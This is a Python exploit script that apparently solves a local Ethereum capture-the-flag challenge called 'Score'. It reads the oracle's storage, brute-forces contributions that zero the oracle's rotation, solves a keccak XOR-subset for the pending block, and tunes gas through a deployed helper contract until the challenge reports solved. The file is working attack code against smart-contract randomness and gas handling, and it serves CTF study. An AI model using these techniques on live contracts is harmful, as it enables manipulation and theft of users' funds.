#!/usr/bin/env python3
"""
Score CTF - Optimized Solve Script
Usage: python solve2.py
"""

import json
import os
import subprocess
import sys
import tempfile
import textwrap
from pathlib import Path

from web3 import Web3


RPC_URL = "http://localhost:8545"
CHALLENGE_ADDR = "0x144420288b943398360A8B81fe0cB5FBa66ACA71"
MASK_256 = (1 << 256) - 1
PRIVATE_KEY_ENV_VAR = "CTF_PLAYER_PRIVATE_KEY"
RPC_URL_ENV_VAR = "CTF_RPC_URL"

if len(sys.argv) == 1:
    rpc_url = os.environ.get(RPC_URL_ENV_VAR, RPC_URL)
    challenge_addr = CHALLENGE_ADDR
    private_key = os.environ.get(PRIVATE_KEY_ENV_VAR)
elif len(sys.argv) == 4:
    rpc_url, private_key, challenge_addr = sys.argv[1], sys.argv[2], sys.argv[3]
else:
    print(
        f"{__doc__}\nEnvironment:\n"
        f"  {PRIVATE_KEY_ENV_VAR}=0x...  # required when private_key is omitted\n"
        f"  {RPC_URL_ENV_VAR}=http://... # optional override for the default RPC placeholder"
    )
    raise SystemExit(1)

if not private_key:
    raise SystemExit(f"missing private key: set {PRIVATE_KEY_ENV_VAR} or pass it as an argument")

w3 = Web3(Web3.HTTPProvider(rpc_url))
assert w3.is_connected(), f"Cannot connect to RPC: {rpc_url}"

account = w3.eth.account.from_key(private_key)
PLAYER = account.address

print(f"[*] Connected  | chain {w3.eth.chain_id}")
print(f"[*] Player     | {PLAYER}")
print(f"[*] Balance    | {w3.from_wei(w3.eth.get_balance(PLAYER), 'ether'):.4f} ETH")


CHALLENGE_ABI = [
    {
        "name": "ORACLE",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "SCORE",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "address"}],
    },
    {
        "name": "isSolved",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "bool"}],
    },
]

ORACLE_ABI = [
    {
        "name": "contribute",
        "type": "function",
        "stateMutability": "payable",
        "inputs": [{"name": "_value", "type": "uint256"}],
        "outputs": [],
    },
    {
        "name": "getRotation",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "uint256"}],
    },
]

SCORE_ABI = [
    {
        "name": "seed",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "bytes32"}],
    },
    {
        "name": "isSolved",
        "type": "function",
        "stateMutability": "view",
        "inputs": [],
        "outputs": [{"type": "bool"}],
    },
]

HELPER_SOURCE = """
pragma solidity ^0.8.18;

contract GasHelper {
    function attempt(address score, uint256[] calldata indices, uint256 callGas)
        external
        returns (bool ok, bytes memory ret)
    {
        (ok, ret) = score.call{gas: callGas}(abi.encodeWithSignature("solve(uint256[])", indices));
    }
}
"""


def build_tx(extra=None):
    tx = {
        "from": account.address,
        "nonce": w3.eth.get_transaction_count(account.address),
        "gasPrice": w3.eth.gas_price,
        "chainId": w3.eth.chain_id,
    }
    if extra:
        tx.update(extra)
    return tx


def send_tx(tx, label="tx"):
    signed = account.sign_transaction(tx)
    txhash = w3.eth.send_raw_transaction(signed.raw_transaction)
    receipt = w3.eth.wait_for_transaction_receipt(txhash)
    status = "SUCCESS" if receipt.status == 1 else "REVERT"
    print(f"    {label}: {txhash.hex()} [{status}] gasUsed={receipt.gasUsed}")
    if receipt.status != 1:
        raise RuntimeError(f"{label} reverted")
    return receipt


def send_fn(fn, gas=300000, value=0, label="tx"):
    tx = fn.build_transaction(build_tx({"gas": gas, "value": value}))
    return send_tx(tx, label=label)


def compile_helper():
    with tempfile.TemporaryDirectory() as tmpdir:
        src = Path(tmpdir) / "GasHelper.sol"
        src.write_text(textwrap.dedent(HELPER_SOURCE))
        proc = subprocess.run(
            ["solc", "--optimize", "--combined-json", "abi,bin", str(src)],
            check=True,
            capture_output=True,
            text=True,
        )
        payload = json.loads(proc.stdout)
        for name, artifact in payload["contracts"].items():
            if name.endswith(":GasHelper"):
                abi = artifact["abi"]
                if isinstance(abi, str):
                    abi = json.loads(abi)
                return abi, artifact["bin"]
    raise RuntimeError("GasHelper compilation failed")


def deploy_helper():
    abi, bytecode = compile_helper()
    factory = w3.eth.contract(abi=abi, bytecode=bytecode)
    tx = factory.constructor().build_transaction(build_tx({"gas": 800000}))
    receipt = send_tx(tx, label="deploy-helper")
    print(f"[*] Helper     | {receipt.contractAddress}")
    return w3.eth.contract(address=receipt.contractAddress, abi=abi)


def oracle_rotation(entropy, scale, contributor_count, balance):
    key = int.from_bytes(
        w3.solidity_keccak(["uint256", "uint256"], [entropy, contributor_count]),
        "big",
    )
    hi = key >> 128
    lo = key & ((1 << 128) - 1)
    mixed = hi ^ ((lo << 64) & MASK_256)
    mixed = ((mixed >> 7) | ((mixed << 249) & MASK_256)) & MASK_256

    reconstructed = ((balance // scale) * scale) ^ (balance % scale)
    return (mixed ^ reconstructed) % 128


def next_entropy(entropy, value, sender):
    return int.from_bytes(
        w3.solidity_keccak(["uint256", "uint256", "address"], [entropy, value, sender]),
        "big",
    )


def find_contributions_for_live_state(oracle_addr):
    entropy0 = int.from_bytes(w3.eth.get_storage_at(oracle_addr, 0), "big")
    scale0 = int.from_bytes(w3.eth.get_storage_at(oracle_addr, 1), "big")
    contributor_count0 = int.from_bytes(w3.eth.get_storage_at(oracle_addr, 2), "big")
    balance = w3.eth.get_balance(oracle_addr)

    print(f"[*] Oracle slot0 entropy = 0x{entropy0:064x}")
    print(f"[*] Oracle slot1 scale   = {scale0}")
    print(f"[*] Oracle slot2 count   = {contributor_count0}")
    print(f"[*] Oracle balance       = {balance}")

    # First ensure the contributor gate is satisfied and scale exceeds balance.
    prefix = []
    entropy = entropy0
    scale = scale0
    contributor_count = contributor_count0

    while contributor_count < 3:
        value = balance + contributor_count + 1 if scale <= balance else contributor_count + 1
        prefix.append(value)
        entropy = next_entropy(entropy, value, PLAYER)
        scale += value
        contributor_count += 1

    if scale <= balance:
        value = balance - scale + 1
        prefix.append(value)
        entropy = next_entropy(entropy, value, PLAYER)
        scale += value
        contributor_count += 1

    # From the live state, find a single exact reroll offline.
    for candidate in range(1, 500000):
        next_e = next_entropy(entropy, candidate, PLAYER)
        next_s = scale + candidate
        next_c = contributor_count + 1
        if oracle_rotation(next_e, next_s, next_c, balance) == 0:
            values = prefix + [candidate]
            print(f"[*] Chosen contributions: {values}")
            return values

    raise RuntimeError("failed to find a deterministic oracle calibration from live state")


def keccak_element(seed, index, block_number):
    return int.from_bytes(
        w3.solidity_keccak(["bytes32", "uint256", "uint256"], [seed, index, block_number]),
        "big",
    )


def solve_xor_subset(seed, block_number, candidate_count=320):
    target = int.from_bytes(
        w3.solidity_keccak(["bytes32", "uint256"], [seed, block_number]),
        "big",
    )

    basis = [0] * 256
    masks = [0] * 256

    for idx in range(candidate_count):
        cur = keccak_element(seed, idx, block_number)
        cur_mask = 1 << idx

        while cur:
            pivot = cur.bit_length() - 1
            if basis[pivot] == 0:
                basis[pivot] = cur
                masks[pivot] = cur_mask
                break
            cur ^= basis[pivot]
            cur_mask ^= masks[pivot]

    cur = target
    cur_mask = 0
    while cur:
        pivot = cur.bit_length() - 1
        if basis[pivot] == 0:
            return None
        cur ^= basis[pivot]
        cur_mask ^= masks[pivot]

    indices = [idx for idx in range(candidate_count) if (cur_mask >> idx) & 1]
    return indices


def get_pending_context():
    try:
        pending = w3.eth.get_block("pending")
        if pending and pending.get("number") is not None:
            return "pending", pending["number"]
    except Exception:
        pass
    latest = w3.eth.block_number
    return "latest", latest


def find_indices_for_block(seed, block_number):
    for count in (280, 320, 384, 448, 512):
        indices = solve_xor_subset(seed, block_number, candidate_count=count)
        if indices is not None:
            print(f"[*] Block {block_number} solved with {len(indices)} indices from {count} candidates")
            return indices
    raise RuntimeError(f"failed to solve XOR system for block {block_number}")


def attempt_ok(helper, score_addr, indices, call_gas, block_id):
    outer_gas = max(700000, call_gas + 200000)
    try:
        ok, _ = helper.functions.attempt(score_addr, indices, call_gas).call(
            {"from": PLAYER, "gas": outer_gas},
            block_identifier=block_id,
        )
        return ok
    except Exception:
        return False


def find_working_call_gas(helper, score_addr, indices, block_id):
    coarse_hit = None

    for gas in range(90000, 360001, 2000):
        if attempt_ok(helper, score_addr, indices, gas, block_id):
            coarse_hit = gas
            break

    if coarse_hit is None:
        return None

    start = max(60000, coarse_hit - 4000)
    end = coarse_hit + 4000
    for gas in range(start, end + 1, 250):
        if attempt_ok(helper, score_addr, indices, gas, block_id):
            return gas
    return coarse_hit


def calibrate_oracle(oracle):
    values = find_contributions_for_live_state(oracle.address)
    print(f"[*] Sending {len(values)} deterministic oracle contributions")
    for idx, value in enumerate(values, start=1):
        send_fn(oracle.functions.contribute(value), gas=150000, label=f"contribute-{idx}")

    rotation = oracle.functions.getRotation().call()
    print(f"[*] Oracle rotation after calibration = {rotation}")
    if rotation != 0:
        raise RuntimeError("oracle calibration failed")


def exploit(challenge, score, helper):
    seed = score.functions.seed().call()
    print(f"[*] Seed       | {seed.hex()}")

    for attempt in range(1, 21):
        if challenge.functions.isSolved().call():
            return True

        block_id, block_number = get_pending_context()
        indices = find_indices_for_block(seed, block_number)
        call_gas = find_working_call_gas(helper, score.address, indices, block_id)

        if call_gas is None:
            print(f"[*] Attempt {attempt}: no working gas found for {block_id} block {block_number}")
            continue

        print(f"[*] Attempt {attempt}: {block_id} block {block_number}, inner gas {call_gas}")
        receipt = send_fn(
            helper.functions.attempt(score.address, indices, call_gas),
            gas=max(700000, call_gas + 220000),
            label=f"solve-{attempt}",
        )
        _ = receipt

        if challenge.functions.isSolved().call():
            return True

        print("[*] Block moved or gas window shifted, retrying")

    return challenge.functions.isSolved().call()


def main():
    challenge = w3.eth.contract(
        address=w3.to_checksum_address(challenge_addr),
        abi=CHALLENGE_ABI,
    )
    oracle = w3.eth.contract(
        address=challenge.functions.ORACLE().call(),
        abi=ORACLE_ABI,
    )
    score = w3.eth.contract(
        address=challenge.functions.SCORE().call(),
        abi=SCORE_ABI,
    )

    print(f"[*] Challenge  | {challenge.address}")
    print(f"[*] Oracle     | {oracle.address}")
    print(f"[*] Score      | {score.address}")
    print(f"[*] Solved     | {challenge.functions.isSolved().call()}")

    calibrate_oracle(oracle)
    helper = deploy_helper()

    solved = exploit(challenge, score, helper)
    print(f"[*] Final solved state: {solved}")
    if not solved:
        sys.exit(2)


if __name__ == "__main__":
    main()
